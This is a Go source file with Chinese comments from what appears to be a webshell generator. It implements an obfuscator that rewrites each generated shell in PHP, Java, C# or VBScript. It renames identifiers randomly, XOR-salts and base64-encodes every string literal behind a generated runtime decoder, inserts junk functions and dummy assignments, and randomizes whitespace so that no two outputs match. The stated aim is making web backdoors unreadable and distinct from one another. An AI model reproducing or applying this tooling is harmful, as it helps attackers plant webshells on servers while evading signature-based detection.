package payload

// 生成期混淆器：每个马文件在生成时重新随机化，产物之间互不相同。
//
//   - 标识符：引擎自己的 xt*/Xt*/XTK/Q 等名字全部替换为随机短名；
//     PHP 额外把所有普通变量（除超全局）换名；
//   - 字符串：全部字面量编码成「base64 + 每次随机 salt」的运行时解码调用
//     （VBScript 用数字数组 + Chr 拼接，避免每个字符串都起 COM 对象）；
//   - 结构：注入随机垃圾函数与无效赋值语句，打散可读结构；
//   - 空白：缩进、空行随机化，注释全部删除。

import (
	"encoding/base64"
	"fmt"
	"math/rand"
	"strconv"
	"strings"
)

type obfuscator struct {
	lang  string
	rng   *rand.Rand
	names map[string]string // 原名 -> 新名（VB 用小写键）
	used  map[string]bool
	dec   string // 字符串解码函数名
	salt  [8]byte
}

func newObfuscator(lang string, seed int64) *obfuscator {
	o := &obfuscator{
		lang:  lang,
		rng:   rand.New(rand.NewSource(seed)),
		names: map[string]string{},
		used:  map[string]bool{},
	}
	for i := range o.salt {
		o.salt[i] = byte(o.rng.Intn(256))
	}
	return o
}

// lex 按语言选择词法。
func (o *obfuscator) lex(src string) []token {
	switch o.lang {
	case "php":
		return lexPHP(src)
	case "java":
		return lexCLike(src, false)
	case "cs":
		return lexCLike(src, true)
	default:
		return lexVB(src)
	}
}

// run 对一组同源文件做统一换名（decl 与 main 共享映射）。
func (o *obfuscator) run(parts ...string) []string {
	toks := make([][]token, len(parts))
	for i, p := range parts {
		toks[i] = o.lex(p)
	}
	// 先把源码里已有的标识符全部登记，随机名（含解码函数名）不能与它们冲突。
	for _, ts := range toks {
		for _, t := range ts {
			if t.kind == tkIdent {
				o.used[o.key(t.text)] = true
			}
		}
	}
	o.dec = o.name()
	for _, ts := range toks {
		for _, t := range ts {
			if t.kind == tkIdent && o.wanted(t.text) {
				o.assign(t.text)
			}
		}
	}
	outs := make([]string, len(parts))
	for i, ts := range toks {
		outs[i] = o.render(ts)
	}
	return outs
}

func (o *obfuscator) wanted(ident string) bool {
	switch o.lang {
	case "php":
		if strings.HasPrefix(ident, "$") {
			base := ident[1:]
			// 超全局变量保持原名；$GLOBALS 也保持原名（载荷里用它存放
			// 运行时拼装的函数名表，见 php.txt 顶部）。
			if base == "GLOBALS" {
				return false
			}
			return !strings.HasPrefix(base, "_")
		}
		return strings.HasPrefix(strings.ToLower(ident), "xt")
	case "java", "cs":
		return strings.HasPrefix(strings.ToLower(ident), "xt")
	case "vb":
		l := strings.ToLower(ident)
		return strings.HasPrefix(l, "xt") || l == "q"
	}
	return false
}

func (o *obfuscator) key(ident string) string {
	if o.lang == "vb" {
		return strings.ToLower(ident)
	}
	return ident
}

func (o *obfuscator) assign(ident string) {
	k := o.key(ident)
	if _, ok := o.names[k]; ok {
		return
	}
	name := o.name()
	if strings.HasPrefix(ident, "$") {
		name = "$" + name
	}
	o.names[k] = name
}

func (o *obfuscator) lookup(ident string) (string, bool) {
	n, ok := o.names[o.key(ident)]
	return n, ok
}

func (o *obfuscator) name() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
	for {
		n := 4 + o.rng.Intn(4)
		var b strings.Builder
		b.WriteByte(byte('a' + o.rng.Intn(26)))
		for i := 1; i < n; i++ {
			b.WriteByte(alphabet[o.rng.Intn(len(alphabet))])
		}
		s := b.String()
		if o.used[s] || reserved[o.lang][s] || strings.HasPrefix(s, "xt") {
			continue
		}
		o.used[s] = true
		return s
	}
}

func (o *obfuscator) render(toks []token) string {
	var b strings.Builder
	for _, t := range toks {
		switch t.kind {
		case tkComment:
			// 丢掉注释
		case tkSpace:
			b.WriteString(o.space(t.text))
		case tkString:
			if t.interp {
				b.WriteString(t.text)
			} else {
				b.WriteString(o.stringExpr(t.val))
			}
		case tkIdent:
			if n, ok := o.lookup(t.text); ok {
				b.WriteString(n)
			} else {
				b.WriteString(t.text)
			}
		default:
			b.WriteString(t.text)
		}
	}
	return b.String()
}

func (o *obfuscator) space(text string) string {
	nl := strings.Count(text, "\n")
	if nl == 0 {
		return strings.Repeat(" ", 1+o.rng.Intn(2))
	}
	crlf := strings.Contains(text, "\r\n")
	var b strings.Builder
	for i := 0; i < nl; i++ {
		if crlf {
			b.WriteString("\r\n")
		} else {
			b.WriteString("\n")
		}
		b.WriteString(strings.Repeat(" ", o.rng.Intn(6)))
	}
	return b.String()
}

// stringExpr 生成「运行时还原字面量」的表达式。
func (o *obfuscator) stringExpr(val string) string {
	switch o.lang {
	case "php":
		return o.dec + "('" + o.encode(val) + "')"
	case "java", "cs":
		return o.dec + "(\"" + o.encode(val) + "\")"
	default:
		return o.vbStringExpr(val)
	}
}

// encode 对字面量做 salt 异或后 base64。
func (o *obfuscator) encode(val string) string {
	b := []byte(val)
	for i := range b {
		b[i] ^= o.salt[i&7]
	}
	return base64.StdEncoding.EncodeToString(b)
}

func (o *obfuscator) vbStringExpr(val string) string {
	if val == "" {
		return o.dec + "(Array())"
	}
	b := []byte(val)
	var parts []string
	for i := 0; i < len(b); i += 32 {
		end := i + 32
		if end > len(b) {
			end = len(b)
		}
		nums := make([]string, 0, end-i)
		for _, c := range b[i:end] {
			nums = append(nums, strconv.Itoa(int(c)))
		}
		parts = append(parts, o.dec+"(Array("+strings.Join(nums, ",")+"))")
	}
	return strings.Join(parts, "&")
}

// decoder 生成解码函数源码（内部变量也随机）。
func (o *obfuscator) decoder() string {
	salt := make([]string, len(o.salt))
	for i, b := range o.salt {
		salt[i] = strconv.Itoa(int(b))
	}
	saltList := strings.Join(salt, ",")
	a, b, c, d, e := o.name(), o.name(), o.name(), o.name(), o.name()
	switch o.lang {
	case "php":
		return fmt.Sprintf("function %s($%s){$%s=base64_decode($%s);$%s=array(%s);$%s='';"+
			"for($%s=0;$%s<strlen($%s);$%s++){$%s.=chr(ord($%s[$%s])^$%s[$%s&7]);}return $%s;}",
			o.dec, a, b, a, c, saltList, d, e, e, b, e, d, b, e, c, e, d)
	case "java":
		return fmt.Sprintf("static String %s(String %s){byte[] %s=java.util.Base64.getDecoder().decode(%s);"+
			"int[] %s=new int[]{%s};StringBuilder %s=new StringBuilder();"+
			"for(int %s=0;%s<%s.length;%s++){%s.append((char)((%s[%s]&255)^%s[%s&7]));}return %s.toString();}",
			o.dec, a, b, a, c, saltList, d, e, e, b, e, d, b, e, c, e, d)
	case "cs":
		return fmt.Sprintf("static string %s(string %s){byte[] %s=System.Convert.FromBase64String(%s);"+
			"int[] %s=new int[]{%s};char[] %s=new char[%s.Length];"+
			"for(int %s=0;%s<%s.Length;%s++){%s[%s]=(char)(%s[%s]^%s[%s&7]);}return new string(%s);}",
			o.dec, a, b, a, c, saltList, d, b, e, e, b, e, d, e, b, e, c, e, d)
	default:
		return fmt.Sprintf("Function %s(%s)\nDim %s, %s\n%s = \"\"\nFor %s = 0 To UBound(%s)\n"+
			"%s = %s & Chr(%s(%s))\nNext\n%s = %s\nEnd Function",
			o.dec, a, b, c, b, c, a, b, b, a, c, o.dec, b)
	}
}

// junkFuncs 生成 1~3 个不会被调用的函数，打散可读结构。
func (o *obfuscator) junkFuncs() string {
	n := 1 + o.rng.Intn(3)
	var parts []string
	for i := 0; i < n; i++ {
		fn := o.name()
		mod := 97 + o.rng.Intn(150)
		steps := 5 + o.rng.Intn(9)
		a, b, c, d := o.name(), o.name(), o.name(), o.name()
		switch o.lang {
		case "php":
			parts = append(parts, fmt.Sprintf("function %s($%s,$%s){$%s=0;for($%s=0;$%s<%d;$%s++){$%s=($%s+$%s*$%s+$%s)%%%d;}return $%s;}",
				fn, a, b, c, d, d, steps, d, c, c, a, d, b, mod, c))
		case "java":
			parts = append(parts, fmt.Sprintf("static int %s(int %s,int %s){int %s=0;for(int %s=0;%s<%d;%s++){%s=(%s+%s*%s+%s)%%%d;}return %s;}",
				fn, a, b, c, d, d, steps, d, c, c, a, d, b, mod, c))
		case "cs":
			parts = append(parts, fmt.Sprintf("static int %s(int %s,int %s){int %s=0;for(int %s=0;%s<%d;%s++){%s=(%s+%s*%s+%s)%%%d;}return %s;}",
				fn, a, b, c, d, d, steps, d, c, c, a, d, b, mod, c))
		default:
			parts = append(parts, fmt.Sprintf("Function %s(%s,%s)\nDim %s, %s\n%s = 0\nFor %s = 0 To %d\n%s = (%s + %s * %s + %s) Mod %d\nNext\n%s = %s\nEnd Function",
				fn, a, b, c, d, c, d, steps, c, c, a, d, b, mod, fn, c))
		}
	}
	return strings.Join(parts, "\n")
}

// junkStmt 生成一条无害的无效赋值语句（放在主流程最前面）。
func (o *obfuscator) junkStmt() string {
	v := o.name()
	n := o.rng.Intn(9000) + 1000
	switch o.lang {
	case "php":
		return fmt.Sprintf("$%s=%d;", v, n)
	case "java", "cs":
		return fmt.Sprintf("int %s=%d;", v, n)
	default:
		return fmt.Sprintf("%s=%d", v, n)
	}
}

// reserved 是生成随机名时要避开的语言关键字/常用内建名。
var reserved = map[string]map[string]bool{
	"php": set("function", "return", "if", "else", "elseif", "for", "foreach", "while", "switch",
		"case", "break", "continue", "echo", "print", "global", "static", "class", "new", "array",
		"isset", "unset", "empty", "true", "false", "null", "and", "or", "xor", "not", "as", "use",
		"php", "self", "parent", "list", "each", "die", "exit", "include", "require", "function_exists"),
	"java": set("int", "long", "byte", "char", "boolean", "void", "static", "final", "class", "new",
		"return", "if", "else", "for", "while", "try", "catch", "finally", "throw", "throws",
		"import", "package", "public", "private", "protected", "extends", "implements", "interface",
		"null", "true", "false", "this", "super", "instanceof", "break", "continue", "case", "switch",
		"string", "length", "indexof", "getbytes", "equals", "tostring", "append"),
	"cs": set("int", "long", "byte", "char", "bool", "void", "static", "readonly", "class", "new",
		"return", "if", "else", "for", "while", "try", "catch", "finally", "throw", "using",
		"namespace", "public", "private", "protected", "internal", "null", "true", "false", "this",
		"base", "as", "is", "break", "continue", "case", "switch", "string", "length", "tostring",
		"substring", "indexof", "equals", "guid", "convert"),
	"vb": set("dim", "redim", "if", "then", "else", "elseif", "end", "for", "to", "step", "next",
		"do", "loop", "while", "wend", "function", "sub", "call", "set", "let", "new", "class",
		"true", "false", "nothing", "empty", "null", "and", "or", "not", "xor", "mod", "is",
		"on", "error", "resume", "goto", "select", "case", "with", "each", "in", "byval", "byref",
		"response", "request", "server", "session", "application", "len", "mid", "left", "right",
		"chr", "asc", "replace", "split", "join", "trim", "cstr", "clng", "ubound", "lbound"),
}

func set(words ...string) map[string]bool {
	m := make(map[string]bool, len(words))
	for _, w := range words {
		m[w] = true
	}
	return m
}
